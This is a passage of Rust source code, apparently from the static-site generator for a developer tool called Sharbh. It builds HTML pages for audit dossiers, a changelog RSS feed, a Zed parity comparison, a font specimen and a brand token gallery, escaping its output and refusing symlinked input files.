        if jtbd_slug.is_none()
            && (lower.contains("jobs-to-be-done")
                || lower.contains("jtbd")
                || lower.contains("switching cost")
                || lower.contains("personas"))
        {
            jtbd_slug = Some(&item.slug);
        }
        if fmea_slug.is_none()
            && (lower.contains("failure-mode")
                || lower.contains("failure mode")
                || lower.contains("fmea")
                || lower.contains("risk matrix"))
        {
            fmea_slug = Some(&item.slug);
        }
        if gtm_slug.is_none()
            && (lower.contains("go-to-market")
                || lower.contains("gtm strategy")
                || lower.contains("gtm"))
        {
            gtm_slug = Some(&item.slug);
        }
    }

    let matched = [
        ("SWOT", swot_slug),
        ("STRIDE", stride_slug),
        ("TCO", tco_slug),
        ("JTBD", jtbd_slug),
        ("FMEA", fmea_slug),
        ("GTM", gtm_slug),
    ];
    let count = matched.iter().filter(|(_, s)| s.is_some()).count();
    let count_pill = if count == 6 {
        "status-pill--ok"
    } else {
        "status-pill--warn"
    };

    let mut out = format!(
        "<div class=\"framework-strip\" aria-label=\"Strategic frameworks\">\
<span class=\"status-pill {count_pill}\">{count}/6 Frameworks</span>"
    );
    for (label, slug) in matched {
        if let Some(s) = slug {
            out.push_str(&format!(
                "<a class=\"badge-pill framework-pill\" href=\"#{}\">{label}</a>",
                html_escape(s)
            ));
        }
    }
    out.push_str("</div>\n");

    if let Some(slug) = gtm_slug {
        let gtm = extract_gtm_summary(md);
        out.push_str("<aside class=\"gtm-callout\" aria-label=\"Go-to-Market summary\">\n");
        out.push_str("<div class=\"gtm-callout-head\">GO-TO-MARKET (GTM) SUMMARY</div>\n");
        if gtm.icp_or_positioning.is_some() || gtm.counter_playbook.is_some() {
            out.push_str("<ul class=\"gtm-callout-list\">");
            if let Some(pos) = gtm.icp_or_positioning {
                out.push_str(&format!(
                    "<li><strong>Positioning:</strong> {}</li>",
                    html_escape(&pos)
                ));
            }
            if let Some(counter) = gtm.counter_playbook {
                out.push_str(&format!(
                    "<li><strong>Sharbh Counter-GTM:</strong> {}</li>",
                    html_escape(&counter)
                ));
            }
            out.push_str("</ul>\n");
        }
        out.push_str(&format!(
            "<div class=\"gtm-callout-links\">\
<a href=\"#{}\">Read full GTM section</a>\
<a href=\"{}\">Master GTM Strategy {}</a>\
</div>\n</aside>\n",
            html_escape(slug),
            html_escape(gtm_guide_href),
            icon("arrow-right"),
        ));
    }
    out
}

fn emit_audit_dossiers(
    ctx: &ShellCtx<'_>,
    data: &SiteData,
    route_map: &BTreeMap<String, String>,
    prefix: &str,
    gtm_guide_route: &str,
    pages: &mut BTreeMap<String, String>,
) -> Result<(), SiteError> {
    let resolver = ctx.resolver;
    let gtm_guide_href = resolver.href(gtm_guide_route);
    let index_label = if prefix == "/tools" { "Tools" } else { "Audit" };
    for tool in &data.tools {
        let path = data.repo_root.join(&tool.dossier_path);
        let meta = match fs::symlink_metadata(&path) {
            Ok(m) => m,
            Err(_) => continue,
        };
        if meta.file_type().is_symlink() {
            return Err(SiteError::SecurityViolation(format!(
                "Refusing to read symlinked dossier '{}'.",
                path.display()
            )));
        }
        if !meta.file_type().is_file() {
            continue;
        }
        let md = crate::read_regular_utf8_capped(&path, crate::MAX_SITE_TEXT_FILE_BYTES)?;
        let src_dir = Path::new(&tool.dossier_path)
            .parent()
            .and_then(Path::to_str)
            .unwrap_or("dossiers");
        let rendered = render_markdown_doc_with_assets(
            &md,
            &resolver.base_path,
            Some(src_dir),
            route_map,
            &resolver.asset_versions,
        );
        let pill = match tool.verdict_code {
            "sup" => "status-pill--accent",
            "fnd" => "status-pill--info",
            "int" => "status-pill--ok",
            _ => "status-pill--danger",
        };
        let framework_header = render_dossier_framework_header(&rendered.toc, &md, &gtm_guide_href);
        let route = format!("{prefix}/{}/", tool.slug);
        let desc = format!(
            "Clean-room audit dossier for {} ({}, {}).",
            tool.name, tool.verdict, tool.license
        );
        let body = format!(
            "<p class=\"breadcrumb\"><a href=\"{}\">Home</a> / <a href=\"{}\">{index_label}</a> / {}</p>\n\
<article class=\"doc-article\">\n\
<div class=\"doc-meta-bar\">\
<span class=\"status-pill {pill}\">{}</span>\
<span class=\"badge-pill\">{}</span>\
<span class=\"badge-pill\">{}</span>\
<span>{} min read</span>\
<span>Source: <a href=\"https://github.com/Tantrh/sharbh/blob/main/{}\"><code>{}</code></a></span>\
</div>\n{framework_header}{}\n</article>\n",
            resolver.href("/"),
            resolver.href(&format!("{prefix}/")),
            html_escape(&tool.name),
            html_escape(&tool.verdict),
            html_escape(tool.subtrack_label),
            html_escape(&tool.license),
            rendered.read_minutes,
            html_escape(&tool.dossier_path),
            html_escape(&tool.dossier_path),
            rendered.html
        );
        pages.insert(
            route.clone(),
            page_shell_with_meta(
                ctx,
                &route,
                &tool.name,
                &desc,
                &body,
                ShellMeta {
                    compact_footer: true,
                    ..ShellMeta::default()
                },
            ),
        );
    }
    Ok(())
}

fn xml_escape(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&apos;"),
            _ => out.push(ch),
        }
    }
    out
}

fn json_ld_escape(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '<' => out.push_str("\\u003c"),
            '>' => out.push_str("\\u003e"),
            '&' => out.push_str("\\u0026"),
            '\u{2028}' => out.push_str("\\u2028"),
            '\u{2029}' => out.push_str("\\u2029"),
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

fn render_home_json_ld(version: &str, canonical_home: &str, description: &str) -> String {
    format!(
        "<script type=\"application/ld+json\">{{\"@context\":\"https://schema.org\",\"@type\":\"SoftwareApplication\",\"name\":\"Sharbh\",\"applicationCategory\":\"DeveloperApplication\",\"softwareVersion\":\"{}\",\"license\":\"https://www.apache.org/licenses/LICENSE-2.0\",\"url\":\"{}\",\"codeRepository\":\"https://github.com/Tantrh/sharbh\",\"publisher\":{{\"@type\":\"Organization\",\"@id\":\"https://tantrh.com/#org\",\"name\":\"Tantrh\",\"url\":\"https://tantrh.com/\"}},\"author\":{{\"@type\":\"Person\",\"name\":\"Sarvex Jatasra\"}},\"description\":\"{}\"}}</script>\n",
        json_ld_escape(version),
        json_ld_escape(canonical_home),
        json_ld_escape(description),
    )
}

fn rfc2822_date(iso: &str) -> Option<String> {
    let mut parts = iso.trim().split('-');
    let year: i32 = parts.next()?.parse().ok()?;
    let month: usize = parts.next()?.parse().ok()?;
    let day: i32 = parts.next()?.parse().ok()?;
    if !(1..=12).contains(&month) || !(1..=31).contains(&day) {
        return None;
    }
    const MONTHS: [&str; 12] = [
        "Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec",
    ];
    const DAYS: [&str; 7] = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
    const OFFSETS: [i32; 12] = [0, 3, 2, 5, 0, 3, 5, 1, 4, 6, 2, 4];
    let y = if month < 3 { year - 1 } else { year };
    let dow = ((y + y / 4 - y / 100 + y / 400 + OFFSETS[month - 1] + day).rem_euclid(7)) as usize;
    Some(format!(
        "{}, {:02} {} {:04} 00:00:00 +0000",
        DAYS[dow],
        day,
        MONTHS[month - 1],
        year
    ))
}

fn render_changelog_rss(changelog_md: &str, resolver: &UrlResolver, version: &str) -> String {
    let mut sections: Vec<(String, Option<String>, String)> = Vec::new();
    let mut cur_title: Option<String> = None;
    let mut cur_date: Option<String> = None;
    let mut cur_body = String::new();
    for line in changelog_md.lines() {
        if let Some(heading) = line.strip_prefix("## [") {
            if let Some(t) = cur_title.take() {
                sections.push((t, cur_date.take(), std::mem::take(&mut cur_body)));
            }
            let title = format!("[{heading}");
            let date = heading
                .split_once("] - ")
                .map(|(_, d)| d.trim().to_owned())
                .filter(|d| d.len() == 10);
            cur_title = Some(title);
            cur_date = date;
        } else if cur_title.is_some() {
            cur_body.push_str(line);
            cur_body.push('\n');
        }
    }
    if let Some(t) = cur_title {
        sections.push((t, cur_date, cur_body));
    }

    let site_url = resolver.canonical("/");
    let changelog_url = "https://github.com/Tantrh/sharbh/blob/main/CHANGELOG.md";
    let mut xml = format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
<rss version=\"2.0\">\n\
  <channel>\n\
    <title>Sharbh Changelog (v{})</title>\n\
    <link>{}</link>\n\
    <description>Sharbh releases and repository changes.</description>\n",
        xml_escape(version),
        xml_escape(&site_url)
    );
    for (idx, (title, date_opt, body)) in sections.iter().enumerate() {
        let trimmed = body.trim();
        let desc: String = if trimmed.chars().count() > 1200 {
            let prefix: String = trimmed.chars().take(1197).collect();
            format!("{prefix}...")
        } else {
            trimmed.to_owned()
        };
        let guid = format!("sharbh-changelog-{idx}-{}", title.replace(' ', "-"));
        xml.push_str("    <item>\n");
        xml.push_str(&format!("      <title>{}</title>\n", xml_escape(title)));
        xml.push_str(&format!(
            "      <link>{}</link>\n",
            xml_escape(changelog_url)
        ));
        xml.push_str(&format!(
            "      <guid isPermaLink=\"false\">{}</guid>\n",
            xml_escape(&guid)
        ));
        if let Some(d) = date_opt.as_deref().and_then(rfc2822_date) {
            xml.push_str(&format!("      <pubDate>{d}</pubDate>\n"));
        }
        xml.push_str(&format!(
            "      <description>{}</description>\n",
            xml_escape(&desc)
        ));
        xml.push_str("    </item>\n");
    }
    xml.push_str("  </channel>\n</rss>\n");
    xml
}

fn render_zed_delta_page(resolver: &UrlResolver, p: &DocPrefix, mode: BuildMode) -> String {
    let tools_href = html_escape(&resolver.href("/tools/"));
    let dossier_links = if mode == BuildMode::Full {
        let zed_dossier = html_escape(&resolver.href("/tools/zed/"));
        let delta_dossier = html_escape(&resolver.href("/tools/zed-delta/"));
        format!(
            "<a class=\"btn\" href=\"{zed_dossier}\">Zed Dossier</a> <a class=\"btn\" href=\"{delta_dossier}\">Zed Delta Dossier</a>"
        )
    } else {
        format!("<a class=\"btn\" href=\"{tools_href}\">Tool Explorer</a>")
    };
    let matrix_href = html_escape(&resolver.href("/matrix/"));
    let downloads_href = html_escape(&resolver.href("/downloads/"));
    let bench_href = html_escape(&resolver.href("/benchmarks/"));
    let freeze_href = html_escape(&resolver.href(&format!("{}/freeze/", p.features)));
    let migrate_zed_href = html_escape(&resolver.href("/migrate/zed/"));
    let zed_guide_href = html_escape(&resolver.href("/docs/guides/zed/"));
    let zed_schema_href = html_escape(&resolver.href("/schema/zed-settings.json"));
    let delta_schema_href = html_escape(&resolver.href("/schema/delta-rpc.json"));
    format!(
        "<h1>Zed &amp; Zed Delta Parity</h1>\n\
<p class=\"prose\">Sharbh delivers clean-room <code>MIT</code>/<code>Apache-2.0</code> parity for both <strong>Zed Editor</strong> and <strong>Zed Delta</strong> (<code>DeltaDB</code>) with zero <code>GPL-3.0</code>/<code>AGPL-3.0</code> linkage and zero proprietary cloud dependency.</p>\n\
<h2>Parity Matrix</h2>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Dimension</th><th>Zed (<code>v1.33.0</code>)</th><th>Zed Delta (<code>delta.dev</code>)</th><th>Sharbh (Clean-Room <code>Apache-2.0</code>/<code>MIT</code>)</th></tr></thead><tbody>\
<tr><td><strong>Views</strong></td><td>GPUI editor, splits, docks, palette</td><td>Thread-first rooms, virtual worktrees</td><td>GPUI <code>Thread</code> &amp; <code>IDE</code> modes, compact Multiplayer Thread pill, <code>srx-tui</code> SSH TUI, <code>srx-web /delta</code>, TV kiosk</td></tr>\
<tr><td><strong>Workflows</strong></td><td>Tasks, DAP (<code>F4</code>), REPL, LSP, Git hunks</td><td>Live threads, Agent Blame, inline comments</td><td>Trust-gated tasks &amp; DAP, snippet expand, Inline Assistant, Edit Prediction, <code>DeltaLog</code>, Multiplayer Threads</td></tr>\
<tr><td><strong>UI &amp; Styles</strong></td><td><code>ThemeFamily</code>, <code>players</code>, relative line numbers</td><td>GPU thread feed, embedded preview tab</td><td>24 Vyuha + HC themes, Git gutter bars, EOL Agent Blame, peer cursors, <code>Rel#</code></td></tr>\
<tr><td><strong>UX &amp; Settings</strong></td><td><code>settings.json</code>, <code>keymap.json</code>, <code>debug.json</code></td><td>BYOK &amp; hosted model routing</td><td>Passive JSONC importers, tighten-only merge, Settings UI modal, status bar pills</td></tr>\
<tr><td><strong>CLI DX</strong></td><td><code>zed [path:line:col]</code>, <code>--diff</code>, <code>--wait</code></td><td><code>delta-claude</code> (<code>AGPL-3.0</code>)</td><td><code>srx [path:line:col]</code>, <code>srx zed import|audit</code>, <code>srx delta record|worktrees|comments|status|log|blame|fork|switch|rewind|comment|audit|share</code>, <code>srx collab join|leave|follow|voice|cursors</code></td></tr>\
<tr><td><strong>Provenance</strong></td><td>Buffer CRDT history</td><td>Closed proprietary <code>DeltaDB</code></td><td><code>DeltaLog</code> keyed by <code>ChangeId</code>, <code>patch_hash</code>, keyed prompt digests, <code>CMD_COLLAB_*</code> (<code>0x00D0..=0x00D4</code>, <code>COLLAB_LIVE_V1 = 1 &lt;&lt; 31</code>)</td></tr>\
<tr><td><strong>Security</strong></td><td>Regex shell allowlist</td><td>Cloud Early Access ToS</td><td><code>Cedar</code> policy gates, <code>srx-sandbox</code>, clean-room <code>srx-collab-worker</code>, <code>500 ms</code> <code>srx://thread/</code> dwell, tar escape block, cloud host refusal</td></tr>\
<tr><td><strong>Surfaces</strong></td><td>Desktop GUI, CLI</td><td>Desktop GUI, partial Web</td><td>6 surfaces: CLI, TUI, Desktop GPUI, IDE, zero-JS Web (read-only peer cursors), Mobile/TV</td></tr>\
</tbody></table></div>\n\
<h2>Zero-Friction Migration Guide</h2>\n\
<details class=\"card\" open><summary><strong>1. Import and audit <code>.zed/</code> configs passively</strong></summary>\n\
<div class=\"code-frame cli-card\"><div class=\"code-head\"><span class=\"code-lang\">shell</span></div>\
<pre><code><span class=\"cli-line\"><span class=\"cli-cmd\">srx zed import . --json</span></span>\n\
<span class=\"cli-line\"><span class=\"cli-cmd\">srx delta audit . --json</span></span></code></pre></div>\n\
<p class=\"prose\">Sharbh parses <code>settings.json</code>, <code>keymap.json</code>, <code>debug.json</code>, <code>snippets.json</code>, <code>tasks.json</code>, and <code>themes/*.json</code> as passive data only. Unsafe keys (<code>agent.always_allow_tool_actions</code>, <code>LD_PRELOAD</code>, <code>DYLD_*</code>, <code>telemetry</code>, <code>delta.dev</code>, and <code>zed.dev</code> URLs) are stripped and reported.</p>\n\
</details>\n\
<details class=\"card\"><summary><strong>2. Share self-hosted Delta threads</strong></summary>\n\
<div class=\"code-frame cli-card\"><div class=\"code-head\"><span class=\"code-lang\">shell</span></div>\
<pre><code><span class=\"cli-line\"><span class=\"cli-cmd\">srx delta share thread-1 --relay https://relay.example.org</span></span>\n\
<span class=\"cli-line\"><span class=\"cli-cmd\">srx src/main.rs:42:5 --diff src/old.rs src/new.rs</span></span></code></pre></div>\n\
<p class=\"prose\">Links use <code>srx://thread/</code> with your self-hosted relay and require a <code>500 ms</code> confirmation dwell before join. Proprietary <code>delta.dev</code>, <code>zed.dev</code>, and <code>zed.industries</code> endpoints are refused.</p>\n\
</details>\n\
<h2>References</h2>\n\
<p><a class=\"btn\" href=\"{tools_href}\">Tool Explorer</a> <a class=\"btn\" href=\"{freeze_href}\">Feature Freeze (FF-155..FF-166, FF-204..FF-207)</a> {dossier_links} <a class=\"btn\" href=\"{migrate_zed_href}\">Migration Guide</a> <a class=\"btn\" href=\"{zed_guide_href}\">Design Guide</a> <a class=\"btn\" href=\"{zed_schema_href}\">Zed Settings Schema</a> <a class=\"btn\" href=\"{delta_schema_href}\">Delta RPC Schema</a> <a class=\"btn\" href=\"{matrix_href}\">Matrix</a> <a class=\"btn\" href=\"{bench_href}\">Benchmarks</a> <a class=\"btn\" href=\"{downloads_href}\">Downloads</a></p>\n"
    )
}

fn render_fonts_specimen_page(resolver: &UrlResolver, target: SiteTarget, p: &DocPrefix) -> String {
    let brand_href = match target {
        SiteTarget::Website => html_escape(&resolver.href("/brand/")),
        SiteTarget::GhPages => html_escape(&resolver.href(&format!("{}/brand/", p.guides))),
    };
    let brand_label = match target {
        SiteTarget::Website => "Brand Studio",
        SiteTarget::GhPages => "Brand Spec",
    };
    let guide_href = html_escape(&resolver.href(&format!("{}/fonts/", p.guides)));
    let arrow = icon("arrow-right");
    let eyebrow_icon = icon("palette");
    format!(
        "<div class=\"eyebrow\">{eyebrow_icon} CLEAN-ROOM APACHE-2.0 TYPOGRAPHY</div>\n\
<h1>Sharbh Nerd Font Live Specimen</h1>\n\
<p class=\"lead\">Interactive preview powered by pure HTML and CSS with zero scripts. Subsets compile in pure Rust to content-hashed WOFF 1.0 files under strict self-only content security headers.</p>\n\
<div class=\"btn-row\"><a class=\"btn\" href=\"{brand_href}\">{brand_label} {arrow}</a><a class=\"btn\" href=\"{guide_href}\">Font Guide {arrow}</a></div>\n\
<section class=\"font-lab\" aria-label=\"Live Font Controls\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-fam\" id=\"fl-fam-mono\" checked>\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-fam\" id=\"fl-fam-strict\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-fam\" id=\"fl-fam-sans\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-st\" id=\"fl-st-reg\" checked>\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-st\" id=\"fl-st-med\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-st\" id=\"fl-st-bold\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-st\" id=\"fl-st-it\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-st\" id=\"fl-st-bi\">\n\
<input class=\"font-opt\" type=\"checkbox\" id=\"fl-lig\" checked>\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-sz\" id=\"fl-sz-15\">\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-sz\" id=\"fl-sz-19\" checked>\n\
<input class=\"font-opt\" type=\"radio\" name=\"fl-sz\" id=\"fl-sz-24\">\n\
<div class=\"font-lab-controls\">\n\
<div class=\"font-lab-group\"><span class=\"font-lab-k\">Family</span><label class=\"filter-pill\" for=\"fl-fam-mono\">Mono</label><label class=\"filter-pill\" for=\"fl-fam-strict\">Strict Mono</label><label class=\"filter-pill\" for=\"fl-fam-sans\">UI Sans</label></div>\n\
<div class=\"font-lab-group\"><span class=\"font-lab-k\">Style</span><label class=\"filter-pill\" for=\"fl-st-reg\">Regular</label><label class=\"filter-pill\" for=\"fl-st-med\">Medium</label><label class=\"filter-pill\" for=\"fl-st-bold\">Bold</label><label class=\"filter-pill\" for=\"fl-st-it\">Italic</label><label class=\"filter-pill\" for=\"fl-st-bi\">Bold Italic</label></div>\n\
<div class=\"font-lab-group\"><span class=\"font-lab-k\">Size</span><label class=\"filter-pill\" for=\"fl-sz-15\">15 px</label><label class=\"filter-pill\" for=\"fl-sz-19\">19 px</label><label class=\"filter-pill\" for=\"fl-sz-24\">24 px</label></div>\n\
<div class=\"font-lab-group\"><label class=\"filter-pill\" for=\"fl-lig\">Ligatures (calt/liga)</label></div>\n\
</div>\n\
<div class=\"font-lab-stage\">\n\
<div class=\"font-lab-sample\"><strong>Coding Ligatures &amp; Native Mono Stems</strong><pre class=\"font-lab-pre\">fn route(x: u32) -&gt; bool {{ x === 0 || x != 1 &amp;&amp; x &lt;= 9 &amp;&amp; x &gt;= 2 }}\n\
match state {{ Ok(v) =&gt; v |&gt; verify &lt;| gate, _ =&gt; 0..=10, /* docs */ // note }}\n\
AVATAR WAVE  MWmw HNhn  0123456789  a e f g k l r y  &lt;-&gt;  ::</pre></div>\n\
<div class=\"font-lab-sample\"><strong>Box Drawing &amp; Powerline Seams</strong><pre class=\"font-lab-pre font-lab-box\">┌──────┐  ╔══════╗  ╭──────╮\n\
│  OK  │  ║ PASS ║  │ LIVE │\n\
└──────┘  ╚══════╝  ╰──────╯\n\
\u{E900} sharbh \u{E0B0} \u{E0A0} main \u{E0B0} \u{E935} \u{E936} \u{F1617}</pre></div>\n\
<div class=\"font-lab-sample\"><strong>Devanagari, Greek, Math &amp; Sanskrit IAST</strong><p class=\"font-lab-line\">शर्भ · धर्म · धर्में · स्वि · अग्नि · प्रत्यङ्गिरा · Śarabheśvara · ∀x ∈ ℝ, λ ≠ ∅, Ω ≤ π</p></div>\n\
</div>\n\
</section>\n\
<h2>Webfont Slices &amp; Budgets</h2>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Slice</th><th>Unicode Range</th><th>Delivery</th></tr></thead><tbody>\
<tr><td><code>latin</code></td><td>ASCII, arrows, Box Drawing, Block Elements, coding ligatures</td><td>Content-hashed WOFF 1.0 (<code>immutable</code>)</td></tr>\
<tr><td><code>scripts</code></td><td>Extended Latin, Sanskrit IAST, Greek, Math, Devanagari</td><td>Loaded on demand via <code>unicode-range</code></td></tr>\
<tr><td><code>symbols</code></td><td>Tantrh icons (<code>U+E900..=U+E936</code>), Powerline, Nerd Font icons</td><td>Loaded on demand via <code>unicode-range</code></td></tr>\
</tbody></table></div>\n\
<p class=\"muted\">Zero font binaries are committed to Git. Run <code>cargo xtask font web-subset --out-dir target/web-fonts</code> locally to rebuild all 23 deterministic slices (including interpolated Medium 500 Mono and UI-Sans Latin and Scripts).</p>\n",
    )
}

fn render_brand_page(
    resolver: &UrlResolver,
    p: &DocPrefix,
    target: SiteTarget,
    data: &SiteData,
) -> String {
    let wallpapers = &data.wallpapers;
    let tokens = [
        (
            "manikya-obsidian",
            "--srx-bg",
            "swatch--bg-d",
            "#180C10",
            "swatch--bg-l",
            "#FFF3F7",
            "Canvas surface",
        ),
        (
            "manikya-elevated",
            "--srx-panel",
            "swatch--panel-d",
            "#211018",
            "swatch--panel-l",
            "#EFE0E6",
            "Panel and reader surface",
        ),
        (
            "manikya-gold",
            "--srx-accent",
            "swatch--accent-d",
            "#DC820A",
            "swatch--accent-l",
            "#8C4B00",
            "Primary brand accent",
        ),
        (
            "warning-gold",
            "--srx-warn",
            "swatch--warn-d",
            "#EAB308",
            "swatch--warn-l",
            "#3B2F00",
            "Warning and caution signal",
        ),
        (
            "focus-gold",
            "--srx-focus",
            "swatch--focus-d",
            "#FDE68A",
            "swatch--focus-l",
            "#0369A1",
            "2 px keyboard focus ring",
        ),
        (
            "signal-red",
            "--srx-danger",
            "swatch--danger-d",
            "#F87171",
            "swatch--danger-l",
            "#B91C1C",
            "Fail, Blocked, Disqualified",
        ),
        (
            "precision-sky",
            "--srx-info",
            "swatch--info-d",
            "#38BDF8",
            "swatch--info-l",
            "#0369A1",
            "Info and Foundation signal",
        ),
        (
            "verified-green",
            "--srx-ok",
            "swatch--ok-d",
            "#4ADE80",
            "swatch--ok-l",
            "#166534",
            "Pass, Interop, Airgap-Local",
        ),
        (
            "ink-primary",
            "--srx-ink",
            "swatch--ink-d",
            "#F8FAFC",
            "swatch--ink-l",
            "#0F172A",
            "Primary headline ink",
        ),
        (
            "slate-muted",
            "--srx-muted",
            "swatch--muted-d",
            "#94A3B8",
            "swatch--muted-l",
            "#475569",
            "Secondary captions",
        ),
    ];
    let mut s = format!(
        "<div class=\"eyebrow\">{} DESIGN SYSTEM &amp; VISUAL GALLERY</div>\n\
<h1>Brand Kit &amp; 11-Family Studio</h1>\n\
<p class=\"lead\">Preview every theme family and the CVD-Safe overlay from <code>brand/tokens.toml</code> (11 symmetric families plus High Contrast, 24 themes, 48 states) strictly on this studio page.</p>\n\
<div class=\"btn-row\"><a class=\"btn btn-primary\" href=\"{}\">Design System Spec {}</a><a class=\"btn\" href=\"{}\">Iconography Spec {}</a><a class=\"btn\" href=\"{}\">Icon System Spec {}</a><a class=\"btn\" href=\"{}\">Font Guide {}</a><a class=\"btn\" href=\"{}\">Voice Kit {}</a></div>\n\
<input class=\"filter-input\" type=\"checkbox\" id=\"brand-preview-light\">\
<label class=\"btn\" for=\"brand-preview-light\">Toggle Light / Dark Card Preview</label>\
<div class=\"brand-preview-box\"><strong>Sharbh Preview Card</strong><p>Primary CTA contrast passes WCAG AA/AAA in both modes.</p><span class=\"preview-cta\">Explore Tools</span></div>\n\
<h2>Live 11-Family Theme Switcher</h2>\n\
<p class=\"muted\">Select any family card below to preview it live across this page, then toggle Light, Auto, or Dark in the header.</p>\n",
        icon("palette"),
        resolver.href(&format!("{}/design-system/", p.guides)),
        icon("arrow-right"),
        resolver.href(&format!("{}/iconography/", p.guides)),
        icon("arrow-right"),
        resolver.href(&format!("{}/icons/", p.guides)),
        icon("arrow-right"),
        resolver.href(&format!("{}/fonts/", p.guides)),
        icon("arrow-right"),
        resolver.href(&format!("{}/voice-kit/", p.guides)),
        icon("arrow-right")
    );
    s.push_str("<input class=\"theme-radio\" type=\"checkbox\" id=\"cvd-safe\">");
    for (idx, &(radio_id, _, _, _, _, _)) in THEME_FAMILIES.iter().enumerate() {
        let checked = if idx == 0 { " checked" } else { "" };
        s.push_str(&format!(
            "<input class=\"theme-radio\" type=\"radio\" name=\"srx-fam\" id=\"{radio_id}\"{checked}>"
        ));
    }
    s.push_str("<div class=\"grid-5\">\n");
    for &(radio_id, slug, name, subtitle, _, _) in &THEME_FAMILIES[..THEME_FAMILIES.len() - 1] {
        s.push_str(&format!(
            "<label class=\"card family-card\" for=\"{radio_id}\"><span class=\"family-card-head\"><span class=\"theme-dot theme-dot--{slug}\"></span><span>{}</span></span><span class=\"family-card-sub\">{}</span></label>\n",
            html_escape(name),
            html_escape(subtitle),
        ));
    }
    s.push_str("</div>\n");
    if let Some(&(hc_id, hc_slug, hc_name, hc_sub, _, _)) = THEME_FAMILIES.last() {
        s.push_str(&format!(
            "<div class=\"a11y-baseline-bar\">\
<label class=\"family-card\" for=\"{hc_id}\"><span class=\"family-card-head\"><span class=\"theme-dot theme-dot--{hc_slug}\"></span><span>{}</span></span><span class=\"family-card-sub\">{}</span></label>\
<label class=\"filter-pill\" for=\"cvd-safe\">Toggle CVD-Safe Overlay</label>\
</div>\n",
            html_escape(hc_name),
            html_escape(hc_sub),
        ));
    }
    s.push_str(
        "<div class=\"brand-ide-stage\" aria-label=\"Live 11-Family ADE Workspace Preview\">\n\
<div class=\"brand-ide-chrome\"><span class=\"stage-dots\" aria-hidden=\"true\"><span class=\"stage-dot stage-dot--r\"></span><span class=\"stage-dot stage-dot--y\"></span><span class=\"stage-dot stage-dot--g\"></span></span><span class=\"brand-ide-title\">sharbh &mdash; sandbox.rs &middot; Live Token Preview</span><span>0 B JS &middot; Pure CSS</span></div>\n\
<div class=\"brand-ide-body\">\n\
<div class=\"brand-ide-tree\"><span class=\"brand-ide-tree-head\">Workspace</span>\
<span class=\"brand-ide-file\"><span>policy.cedar</span><span>ACL</span></span>\
<span class=\"brand-ide-file brand-ide-file--active\"><span>sandbox.rs</span><span>RS</span></span>\
<span class=\"brand-ide-file\"><span>oracle.rs</span><span>TST</span></span></div>\n\
<pre class=\"brand-ide-code\"><code><span class=\"syn-cmt\">// Fail-closed capability check inside srxd</span>\n\
<span class=\"syn-kw\">pub fn</span> <span class=\"syn-fn\">authorize</span>(req: &amp;<span class=\"syn-ty\">ToolCall</span>, policy: &amp;<span class=\"syn-ty\">CedarSet</span>) -&gt; <span class=\"syn-ty\">Decision</span> {{\n\
    <span class=\"syn-kw\">let</span> <span class=\"syn-prop\">egress</span> <span class=\"syn-op\">=</span> <span class=\"syn-ty\">Egress</span>::AirgapLocal;\n\
<span class=\"syn-del\">-   if req.allow_env_read {{ return Decision::Allow; }}</span>\n\
<span class=\"syn-add\">+   if policy.forbids_secret_path(&amp;req.path) {{ return Decision::Deny; }}</span>\n\
    <span class=\"syn-mac\">audit_emit!</span>(<span class=\"syn-str\">&quot;policy.eval&quot;</span>, <span class=\"syn-num\">0</span>, <span class=\"syn-prop\">egress</span>)\n\
}}</code></pre>\n\
</div>\n\
<div class=\"brand-ide-capsule\"><span class=\"brand-ide-sealed\">[SEALED] Safety Capsule</span><span class=\"brand-ide-meta\"><span>Sandbox: Tier 1</span><span>Egress: Airgap-Local</span><span class=\"brand-ide-accent\">Holdout: Isolated</span></span></div>\n\
</div>\n",
    );
    s.push_str(
        "<h2>Core Token Table</h2>\n<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Token</th><th>CSS Variable</th><th>Dark</th><th>Light</th><th>Role</th></tr></thead><tbody>\n",
    );
    for (name, var, dc, dark, lc, light, role) in tokens {
        s.push_str(&format!(
            "<tr><td><code>{name}</code></td><td><code>{var}</code></td><td class=\"nowrap\"><span class=\"swatch {dc}\"></span><code>{dark}</code></td><td class=\"nowrap\"><span class=\"swatch {lc}\"></span><code>{light}</code></td><td>{role}</td></tr>\n"
        ));
    }
    s.push_str(&format!(
        "</tbody></table></div>\n\
<h2>Sharbh Nerd Font Typography</h2>\n\
<p class=\"muted\">First-party clean-room <code>Apache-2.0</code> font suite (14 TrueType variants across Normal UI sans, Mono coding ligatures, and Symbols fallback). Self-hosted subsetted WOFF 1.0 webfonts are built automatically in CI (<code>0 B</code> font binaries in Git); install locally with <code>cargo xtask font install</code>.</p>\n\
<p><a class=\"btn btn-primary\" href=\"{}\">Open Live Font Specimen {}</a></p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Profile Slug</th><th>Source</th><th>SPDX</th><th>UI Family</th><th>Monospace Family</th></tr></thead><tbody>\n\
<tr><td><code>sharbh-nf</code></td><td><code>first-party-sidecar</code></td><td><code>Apache-2.0</code></td><td><code>Sharbh Nerd Font</code></td><td><code>Sharbh Mono Nerd Font</code></td></tr>\n\
